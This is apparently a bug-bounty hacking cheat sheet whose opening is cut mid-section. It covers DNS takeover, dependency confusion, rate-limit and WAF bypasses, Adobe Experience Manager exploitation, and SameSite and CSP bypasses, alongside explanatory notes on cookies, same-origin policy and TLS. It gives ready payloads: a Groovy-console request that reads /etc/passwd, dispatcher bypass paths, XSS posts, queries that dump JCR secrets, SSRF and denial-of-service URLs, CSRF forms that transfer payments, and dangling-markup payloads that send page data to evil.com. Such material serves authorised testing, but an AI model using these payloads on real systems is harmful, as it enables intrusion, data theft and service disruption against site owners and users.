dig ns example.com      # enumerate NS records
whois <nameserver_domain>   # check registrar / availability status
```
- Look for **SERVFAIL** or **REFUSED** responses → indicate nameserver issues / candidate takeover.
- If an NS-referenced domain (e.g. `ns1.exampledns.com` → `exampledns.com`) is available to register, that's the takeover vector.
- Cross-check provider vulnerability status: `github.com/indianajson/can-i-take-over-dns`.
- PoC: register the expired NS domain, add a benign TXT record via the claimed nameserver to confirm control (non-destructive).

### Vulnerable provider sample (can-i-take-over-dns)
| Provider | Status | Fingerprint |
| --- | --- | --- |
| Digital Ocean | Vulnerable | ns1.digitalocean.com |
| DNSMadeEasy | Vulnerable | ns0.dnsmadeeasy.com |
| DNSimple | Vulnerable | ns1.dnsimple.com |

### Tools
- `nuclei` (DNS misconfig / SERVFAIL/REFUSED detection)
- `dnstake` (github.com/pwnesia/dnstake)
- `dnsx` (github.com/projectdiscovery/dnsx) — bulk DNS queries with custom resolvers

---

## Broken Link Injection / Hijacking

External outbound links on the target (social-media handles, external media) that point to deleted/unregistered accounts or resources; attacker re-registers the handle/URL to hijack the content.

### Workflow
1. Manually click external links (social media accounts, external media links).
2. Run a crawler in background:
   ```
   blc -rof --filter-level 3 https://example.com/
   ```
   Output example: `─BROKEN─ https://www.linkedin.com/company/ACME-inc-/ (HTTP_999)`
3. Verify the company does NOT own the target page/handle, then register the company username/URL to claim it.

### Online checkers
- ahrefs.com/broken-link-checker
- deadlinkchecker.com
- brokenlinkcheck.com

### Impact
Content hijacking, information leakage, phishing, **stored XSS** (if hijacked resource is embedded/rendered), impersonation, reputational damage. (E.g. takeover of a company's LinkedIn page via dead link.)

---

## Dependency Confusion (Supply-Chain Substitution)

Installer pulls a malicious public package instead of the intended internal one because package indexing defaults to the **higher version number** across registries.

### Recon — find private package names
- Scan exposed `package.json` / `package-lock.json` (Shodan; nuclei `package-json` disclosure template below).
- Extract internal package names from internal files, public repos, forums.
- Reconstruct front-end source from **source maps** to read `import` statements.

Nuclei template:
```yaml
id: package-json
info:
  name: npm package.json disclosure
  severity: info
  tags: config,exposure
requests:
  - method: GET
    path:
      - "/package.json"
      - "/package-lock.json"
    matchers-condition: and
    matchers:
      - type: word
        words: ["name", "version"]
        condition: and
      - type: word
        words: ["application/json"]
        part: header
      - type: status
        status: [200]
```

### Exploitation
- Publish a package with the **same name** as the internal dependency but a **higher version** to a public registry (npm / PyPI / RubyGems). Indexing pulls the higher public version.
- Execute code via `preinstall` scripts on install (developer machines + internal build servers → RCE).
- Tool: `confused` (github.com/visma-prodsec/confused) — checks names against public registries.

### Data exfiltration (benign PoC channel)
- DNS exfil: encode hostname/username/current path into DNS queries to an attacker-controlled authoritative nameserver and log them (proves execution without payload delivery).

### Root-cause configs
- pip `--extra-index-url` (falls back to public registry on internal miss) — fix: use `--index-url` only.
- JFrog Artifactory / Azure Artifacts default to highest version across feeds.
- Prioritize internal feeds; pin/verify package sources; scoped names.

---

## No Rate Limit (and bypasses)

Target classes (Bugcrowd VRT → Server Security Misconfiguration > No Rate Limiting on Form): Registration, Login, Email-Triggering, SMS-Triggering (P5), Change Password.

### Bypass checklist
- [ ] Reference: HackTricks Rate-Limit-Bypass.
- [ ] On HTTP 429 in Intruder, append throwaway chars to the email/value to make each request "unique": `%00`, `%2e`, `%0d`, `%0a` at end of email.
- [ ] Add `X-Forwarded-For: 127.0.0.1` (IP-based limits).
- [ ] If limit is IP-keyed, use the **IP Rotator** Burp extension.
- [ ] **Remove the `User-Agent` header** entirely (some WAFs only rate-limit known UAs).
- [ ] Mutate the value parameter each request — e.g. change the **phone number** every request to defeat per-target limiting (SMS flooding / impersonation chains).
- [ ] Signup flooding PoC: capture POST add-user → Intruder → `h0tak88r+1000@bugcrowdninja.com` (plus-addressing) → create >400 accounts → report.
- [ ] OTP/2FA endpoints: see "21 Techniques For Bypassing Rate Limiting on OTP/2FA Endpoints."

---

## Exploiting Parser Flaws for Access Bypasses (email parser differentials)

Core vuln: **validation logic differs from parsing logic** — a regex validator accepts an address that the underlying mail library routes/interprets differently, enabling domain spoofing and auth bypass (e.g. signup/SSO that trusts an email domain).

### Email format complexity abused
- Quoted strings, comments, escape sequences, multiple encodings.
- Legacy protocols (UUCP, source routing) can alter delivery path.

### Splitting technique
- Inject special chars (`@`, `>`, null bytes) so validator and mailer disagree on the effective domain → mail delivered to attacker domain while validator sees the trusted domain.

### Encoding attacks
- Unicode manipulation where high codepoints **mod 256** yield special symbols (`@`, `>`).
- Encoded-Word format for layered obfuscation: `=?utf-8?q?...?=`.
- Punycode malformation generating unexpected characters.

### Documented targets / techniques
- **GitHub, Zendesk**: encoded-word splitting → authentication bypass.
- **GitLab**: domain spoofing via ISO-8859-1 encoding.
- **Joomla**: Punycode decoding → style-tag injection → CSRF token theft.

### Methodology
- Probe with encoded payloads, fuzz with **Turbo Intruder**, build the chain, confirm via **SMTP logging** (which domain actually received mail).
- Focus on email-based auth using **Ruby Mail gem** or **PHP IDN / PHPMailer**.

---

## DoS — Exploiting WAF Request-Size Limits (zhero_web_security, June 2024)

Persistent client-side DoS: poison the victim's cookie with a WAF-triggering value so all their subsequent requests return 403.

### Three vulnerabilities chained
1. **WAF size limit** — firewall skips inspection of oversized requests (performance optimization).
2. **Cookie parameter reflection** — a POST parameter is echoed into a `Set-Cookie` header.
3. **Response inspection gap** — WAF doesn't inspect responses, so a malicious value lands in the cookie undetected.

### Attack
- Craft a POST mixing an **oversized dummy parameter** (exceeds WAF inspection threshold → request skipped) with a **malicious payload in the reflected parameter** that lands in `Set-Cookie`.
- Deliver via attacker HTML/JS page (no CSRF token on the endpoint).
- Server sets the malicious cookie; thereafter every victim request carries the WAF-blocking cookie → persistent **403** for the victim.

### Prerequisites / limits
- WAF with default size limit, POST endpoint reflecting param into cookie, missing CSRF validation.
- Not fully remote: requires victim to visit attacker page (unless chained with XSS to set the cookie).

---

## AEM (Adobe Experience Manager) CMS

### Recon
- Collect subdomains → identify AEM with nuclei `technologies/tech-detect.yaml`.
- `python3 aem_hacker.py -u <url> --host <yourvps>` (SSRF callbacks need a public host).
- Fuzz with AEM path wordlist (`fuzzing/service/aem.txt`).

### Tools
- github.com/0ang3el/aem-hacker, github.com/0ang3el/aem-rce-bundle
```
python3 aem_hacker.py    -u <url> --host yourvpshostname   # main usage
python3 aem_discovery.py --file urls.txt --workers 150     # discover AEM urls
python3 aem_enum.py      --url <url>                        # grab usernames/secrets
python3 aem_ssrf2rce.py  --url <url> --fakaem yourvbspy
python3 aem_server.py
```

### Dispatcher bypasses
Bypass CVE-2016-0957 dispatcher filter (blocked `/bin/querybuilder.json`):
```
/bin/querybuilder.json/a.css        => allow
/bin/querybuilder.json/a.html       => allow
/bin/querybuilder.json/a.ico        => allow
/bin/querybuilder.json/a.png        => allow
/bin/querybuilder.json;%0aa.css     => allow
/bin/querybuilder.json/a.1.json     => allow
```
Servlet-selector bypass (when `/a.css` is blocked):
```
/bin/querybuilder.json.servlet.css  => allow
/bin/querybuilder.json.servlet.html => allow
/bin/querybuilder.json.servlet.ico  => allow
/bin/querybuilder.json.servlet.png  => allow
///etc.json                         instead of /etc.json
///bin///querybuilder.json          instead of /bin/querybuilder.json
```

### RCE via exposed Groovy console
```
POST /bin/groovyconsole/post.servlet HTTP/1.1
HOST:script=sef+proc+%3d+"cat+/etc/passwd".execute()%0d%0aprintln+proc.txt
```

### XSS (usergenerated smartlists)
```
POST //////content/usergenerated/etc/commerce/smartlists/vv.json
aa=alert('xss+on+'%2b+document.domain+%2b+'...')%3b

POST /content/usergenerated/etc/commerce/smartlists/xssaaa.html=alert('xss+on+'%2b+document.domain...)%3b

POST /content/usergenerated/etc/commerce/smartlists/xss
edjcr:data=alert('xss+on+'%2b+document.domain...)%3b&jcr:mimeType=text/html
```

### Secrets from JCR repository
JCR stores secrets (passwords, encryption keys, tokens), config, PII, usernames. Use **DefaultGETServlet**, QueryBuilderJsonServlet, QueryBuilderFeedServlet, GQLSearchServlet.

DefaultGETServlet — read JCR nodes + props (selectors: `tidy`, `infinity`, numeric depth -1..99999; formats: json/xml/res):
```
/tidy.3.json          # jcr:root, tidy selector, depth 3, json output
/.1.json
/.ext.json
/.childrenlist.json
# common node guesses: /content /home /var /etc
/etc.json   /etc.s.json   /etc.-1.json   # dump props of child nodes
```
Interesting nodes / props:
```
/etc                       => secrets (pass, enc keys)
/apps/system/config        => passwords
/apps/<x>/config           => passwords
/var                       => private PII
/home                      => password hashes, PII
props: jcr:createdBy, jcr:lastModifiedBy, cq:LastModifiedBy  => AEM usernames
```

### QueryBuilder servlet searches
Paths: `/bin/querybuilder.json`, `/bin/querybuilder.feed.servlet`
```
type=nt:file&nodename=*.zip
path=/home&p.hits-full&p.limit=-1
hasPermission=jcr:write&path=/content
hasPermission=jcr:addChildNodes&path=/content
hasPermission=jcr:modifyProperties&path=/content
p.hits=selective&p.properties=jcr%3alastModifiedBy&property=jcr%3alastModifiedBy&property.operation=unequals&property.value=admin&type=nt%3abase&p.limit=1000
path=/etc&path.flat=true&p.nodedepth=0
path=/etc/replication/agents.author&p.hits-full&p.nodedepth=-1
```

### SSRF
```
# Opensocial proxy
/libs/opensocial/proxy?container=default&url=http://target
/libs/shindig/proxy?container=default&url=http://target

# ReportingServicesProxyServlet (CVE-2018-12809)
/libs/ca/contentinsight/content/proxy.reportingservices.json?url=http://target%23/apil.omniture.com/a&q=a
/libs/cq/contentinsight/proxy/reportingservices.json.GET.servlet?url=http://target%23/apil.omniture.com/a&q=a
/libs/mcm/salesforce/customer.json?checkType=authorize&authorization_url=http://target&customer_key=zzzz&customer_secret=zzzz&redirect_uri=xxxx&code=e

# SiteCatalystServlet
/libs/cq/analytics/components/sitecatalystpage/segments.json.servlet
/libs/cq/analytics/templates/sitecatalyst/jcr:content.segments.json
```

### DoS endpoints
```
/.ext.infinity.json
/.ext.infinity.json?tidy=true
/bin/querybuilder.json?type=nt:base&p.limit=-1
/bin/wcm/search/gql.servlet.json?query=type:base%20limit:..-1&pathPrefix=
/content.assetsearch.json?query=*&start=0&limit=10&random=123
/..assetsearch.json?query=*&start=0&limit=10&random=123
/system/bgservlets/test.json?cycles=999999&interval=0&flushEvery=111111111
```

---

## Website Security Mechanisms (overview)

Core browser/server defenses an operator must map before attacking:

- **SOP (Same-Origin Policy)** — browser-enforced; blocks one origin reading/modifying another's cookies, DOM, JS objects. Origin = scheme + domain + port. Mitigates XSS data theft & CSRF read-back.
- **SameSite cookies** — restricts cookie scope to first-party/same-site context; partial CSRF defense. Values: `Strict` / `Lax` / `None` (`None` requires `Secure`).
- **CORS** — server opt-in to cross-origin resource access via response headers; relaxes SOP in controlled way (declares allowed origins + methods).
- **HTTPS** — encrypts client↔server; defeats eavesdropping, MITM, tampering.
- **CSP** — restricts which origins can load/execute scripts, styles, images, frames; can block inline JS, mitigate clickjacking, report violations.
- **WAF** — filters HTTP traffic; signature + anomaly + allow/deny-list detection of SQLi, XSS, traversal.

---

## Cookie Flags & Prefixes

### Attributes
- `Name` — identifier (can be set without a value).
- `Domain` — domain the cookie is sent to.
- `Path` — URL path scope.
- `Secure` — only sent over HTTPS.
- `Expires` — absolute expiry time.
- `Max-Age` — validity duration in seconds.
- `HttpOnly` — blocks JavaScript (`document.cookie`) access; HTTP-only.
- `SameSite` — controls sending on cross-site requests:
  - `SameSite=Lax` — sent with **cross-site GET from top-level navigation** (e.g. clicking a link). Usability/security balance.
  - `SameSite=Strict` — **never sent on cross-site requests**; strongest CSRF protection.
  - `SameSite=None` — sent on all cross-site requests; requires `Secure`.

### Cookie Prefixes (anti session-fixation / cookie-override)
- `__Secure-` — cookie must be set/sent over HTTPS only.
- `__Host-` — HTTPS only **and** locked to the setting domain (no subdomain can override it); must have `Path=/` and no `Domain`. Strongest binding — gotcha: a missing `__Host-` prefix means a sibling/sub domain can shadow the cookie.

---

## SOP (Same-Origin Policy) — access matrix

Origin = scheme + domain + port; all three must match. Reference `http://normal-website.com/example/example.html`:

| URL accessed | Permitted? |
|---|---|
| `http://normal-website.com/example/` | Yes — same scheme/domain/port |
| `http://normal-website.com/example2/` | Yes |
| `https://normal-website.com/example/` | No — different scheme (and port) |
| `http://en.normal-website.com/example/` | No — different domain |
| `http://www.normal-website.com/example/` | No — different domain |
| `http://normal-website.com:8080/example/` | No — different port |

---

## Bypassing SameSite Cookie Restrictions

### Site vs Origin
- **Site** = eTLD + 1 label (registrable domain).
- **Origin** = scheme + full domain + port.

| Request from | Request to | Same-site? | Same-origin? |
|---|---|---|---|
| `https://example.com` | `https://example.com` | Yes | Yes |
| `https://app.example.com` | `https://intranet.example.com` | Yes | No (domain) |
| `https://example.com` | `https://example.com:8080` | Yes | No (port) |
| `https://example.com` | `https://example.co.uk` | No (eTLD) | No |
| `https://example.com` | `http://example.com` | No (scheme) | No |

Restriction levels: **Strict** (no cross-site), **Lax** (cross-site top-level-navigation GET only), **None** (all).

### Bypass techniques
- **Lax + force a GET** — elicit a top-level-navigation GET (state-changing endpoint that accepts GET):
```html
<script>
    document.location = 'https://vulnerable-website.com/account/transfer-payment?recipient=hacker&amount=1000000';
</script>
```
- **Method-override gadget (Symfony `_method`)** — Symfony honors `_method` in form body over real HTTP method for routing, turning a POST form into a GET for SameSite purposes:
```html
<form action="https://vulnerable-website.com/account/transfer-payment" method="POST">
    <input type="hidden" name="_method" value="GET">
    <input type="hidden" name="recipient" value="hacker">
    <input type="hidden" name="amount" value="1000000">
</form>
```
- **On-site gadgets** — abuse a same-site client-side redirect (open redirect) so the cross-site request becomes same-site by the time it hits the target.
- **Vulnerable sibling/subdomains** — audit all sibling subdomains; an XSS/redirect on any same-site host bypasses the restriction.
- **Newly issued cookies (≈120s window)** — Chrome does **not** enforce Lax on **top-level POST** for the first **120 seconds** after a cookie is issued (SSO compatibility). Exploit:
  - Force the browser to mint a fresh session cookie (e.g. complete an OAuth/SSO login flow during a top-level navigation so current session cookies refresh).
  - Trigger the refresh from a new tab to avoid navigating away; popups are blocked unless user-initiated, so wrap `window.open()` in an `onclick` handler to satisfy the user-gesture requirement, then fire the cross-site POST within the window.

---

## CSP — Bypass Techniques

Example header:
```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted.com; object-src 'none';
```
Directives: `script-src`, `style-src`, `img-src`, `frame-src`.

### Dangling-markup CSP bypass
Inject an **unclosed/incomplete tag**; browser auto-completes / consumes subsequent markup, enabling DOM injection or data exfil without violating `script-src`. Works because the injection is browser-level HTML interpretation, not an inline script the CSP validates.

Step pattern: inject incomplete `<img>`/`<script>` → browser tries to finish it → consumes following markup / exfiltrates page bytes to attacker host.

Dangling-markup / data-exfil payloads:
```html
<img src='http://evil.com/log.cgi?
<meta http-equiv="refresh" content='0; url=http://evil.com/log.php?text=
<meta http-equiv="refresh" content='0;URL=ftp://evil.com?a=
<table background='//your-collaborator-id.burpcollaborator.net?'
<base href='http://evil.com/'>
<button name=xss type=submit formaction='https://google.com'>I get consumed!
<form action=http://google.com><input type="submit">Click Me</input><select name=xss><option
```

### Other CSP bypasses
- **JSONP hijacking** — if `script-src` allows a trusted external domain that hosts a JSONP endpoint, abuse the callback to run JS.
- **Inline event handlers** — if inline JS is (mis)allowed:
```html
<img src="x" onerror="alert(1)">
```
- **Nonce/hash misconfig** — reused nonces across pages, or overly permissive hashes, let attacker-controlled inline script execute.

Reference: PortSwigger — "Evading CSP with DOM-based dangling markup".

---

## WAF Bypassing Techniques

### Payload-level evasion
- **Encoding/obfuscation** — URL-encode, double-URL-encode, base64. e.g. `UNION SELECT` → `%55%4E%49%4F%4E%20%53%45%4C%45%43%54`.
- **Case alteration** — `UnIoN` instead of `UNION` against case-sensitive filters.
- **HTTP Parameter Pollution** — duplicate params `?id=1&id=2`; WAF and origin may pick different occurrences.
- **Null-byte injection** — `%00` to fake string termination; backend may process past it.
- **Alternative content types** — send payload as JSON, or use `text/plain` instead of `application/json`, to dodge key-value-expecting filters.
- **Overlong UTF-8** — encode chars in overlong form, e.g. `/` as `%C0%AF`.

### Avoiding the WAF entirely (architecture-level)
- **Direct origin IP / alternate endpoints** — find the origin IP behind the CDN/WAF (`host`, `dig`, historical DNS) and hit it directly.
- **Unprotected subdomains** — enumerate (`Sublist3r`, `Amass`); not all hosts sit behind the WAF.
- **HTTP request smuggling** — exploit proxy/origin parsing disagreement to slip requests past the WAF.
- **Misconfigured rule scope** — WAF may only protect specific routes/methods (e.g. SQLi blocked on `/login` but open elsewhere); test for inconsistencies.
- **Outbound/SSRF path** — WAFs often don't inspect outbound traffic; payloads via app fetch/webhook calls reach internal services uninspected.
- **Brute-force tuning** — vary methods, split payloads across requests, ride rate-limit thresholds.

---

## SSL/TLS Certificate Lifecycle

### Stages
1. **Request & Enrollment** — submit CSR (domain/org info); CA validates.
2. **Issuance & Provisioning** — CA digitally signs cert; installed on server.
3. **Usage & Monitoring** — track usage/status; ensure timely renew/revoke.
4. **Expiration & Renewal** — certs expire; holder/CA renews to avoid outage; new signed cert issued.

### Revocation checking
- **CRL (Certificate Revocation List)** — CA-signed blocklist of certs revoked before expiry; browsers check it. Signed to prevent tampering.
- **OCSP (Online Certificate Status Protocol)** — real-time alternative to CRL; CA service returns valid/revoked status for a specific cert.

### HTTPS handshake (key exchange)
1. Client generates a random **symmetric key**.
2. Client encrypts it with the **server's public key** (from the cert).
3. Server decrypts with its **private key** (only server can recover the key).
4. Secure channel established (shared symmetric key).
5. All subsequent data encrypted with the symmetric key.

Operator note: cert transparency / CRL / OCSP data are recon goldmines for subdomain and origin discovery.

---

## Tools, Extensions & Bookmarklets

### Tools
- **Burp Suite** — primary proxy (portswigger.net/burp).
- **Blinks** (`github.com/0xAnuj/Blinks`) — automates active scanning on Burp Pro.
- **abnormalizer** (`github.com/JesseClarkND/abnormalizer`) — IDN homograph attack.
- **0xacb.com/normalization_table** — IDN homograph reference.
- **lock.cmpxchg8b.com/rebinder.html** — DNS rebinding test.
- **jsmon** (`github.com/robre/jsmon`) — JS change monitoring for bug bounty.
- **url-tracker** (`github.com/ahussam/url-tracker`) — web-page content change monitor.
- **subdomainfinder.c99.nl** — online subdomain finder.
- **keyhacks** (`github.com/streaak/keyhacks`) — exploit leaked API keys.
- **irongeek homoglyph attack generator**.
- **bbradar.io** — bug bounty program radar.

### Browser Extensions
- Shodan addon; Wappalyzer; TruffleHog (trufflesecurity.com); YesWeHack VDP finder; Authenticator (2FA); FindSomething; Hunter.io; Fake Filler; Find Broken Links; Edge Translate.
- **PwnFox** (`github.com/yeswehack/PwnFox`) — multi-account container + Burp integration.
- **XnlReveal** (`github.com/xnl-h4ck3r/XnlReveal`).
- **methods-discloser** (`github.com/portswigger/methods-discloser`) — HTTP method discovery.
- **domloggerpp** (`github.com/kevin-mizu/domloggerpp`) — DOM sink logging.

### Bookmarklets
- **Extract paths from page source + JS files:**
```javascript
javascript:(function(){var scripts=document.getElementsByTagName("script"),regex=/(?<=(\"|\%27|\`))\/[a-zA-Z0-9_?&=\/\-\#\.]*(?=(\"|\'|\%60))/g;const%20results=new%20Set;for(var%20i=0;i<scripts.length;i++){var%20t=scripts[i].src;""!=t&&fetch(t).then(function(t){return%20t.text()}).then(function(t){var%20e=t.matchAll(regex);for(let%20r%20of%20e)results.add(r[0])}).catch(function(t){console.log("An%20error%20occurred:%20",t)})}var%20pageContent=document.documentElement.outerHTML,matches=pageContent.matchAll(regex);for(const%20match%20of%20matches)results.add(match[0]);function%20writeResults(){results.forEach(function(t){document.write(t+"<br>")})}setTimeout(writeResults,3e3);})();
```
- **Extract URLs from page source:**
```javascript
javascript:(function(){const decodeHTMLEntities=t=>{const e=document.createElement('textarea');return e.innerHTML=t,e.textContent};const urls=[...new Set([...document.documentElement.outerHTML.matchAll(/https?:\/\/[^\s"%'\>\<]+/g)].map(m=>decodeHTMLEntities(m[0])).filter(url=>/^https?:\/\/[^\s\/$.?#].[^\s]*$/.test(url)))];document.body.innerText=urls.join('\n')})();
```
- **Pull URLs from all web-archive sources (add your API key):**
```javascript
javascript:(function(){var domain=prompt("Enter the domain:");if(domain){window.open("https://web.archive.org/cdx/search/cdx?url=*."+domain+"/*&output=text&fl=original&collapse=urlkey","_blank");window.open("https://www.virustotal.com/vtapi/v2/domain/report?apikey=<YOUR-API-Key>&domain="+domain,"_blank");setTimeout(function(){const decodeHTMLEntities=t=>{const e=document.createElement('textarea');return e.innerHTML=t,e.textContent};const urls=[...new Set([...document.documentElement.outerHTML.matchAll(/https?:\/\/[^\s"%'\>\<]+/g)].map(m=>decodeHTMLEntities(m[0])).filter(url=>/^https?:\/\/[^\s\/$.?#].[^\s]*$/.test(url)))];alert(urls.join('\n'));},5000);window.open("https://urlscan.io/api/v1/search/?q=domain:"+domain+"&size=10000","_blank");window.open("https://otx.alienvault.com/api/v1/indicators/domain/"+domain+"/url_list?limit=500","_blank");window.open("https://index.commoncrawl.org/CC-MAIN-2023-06-index?url=*."+domain+"/*&output=json&fl=timestamp,url,mime,status,digest","_blank");}})();
```

---

## Bug Bounty Platforms / Programs

- Aggregators/directories: **Disclose.io**, **BBRadar (bbradar.io)**, **BugBase**, **Bugv**, **YesWeHack VDP finder**.
- Major platforms: **HackerOne**, **Bugcrowd**, **Intigriti**, plus 50+ others.
- Specialized/web3: **Code4rena** (blockchain), **Immunefi** (DeFi), **Zero Day Initiative (ZDI)**.
- Tip: Markdown version of any sec-88 doc page available by appending `.md` to the URL; full index at `llms.txt`.
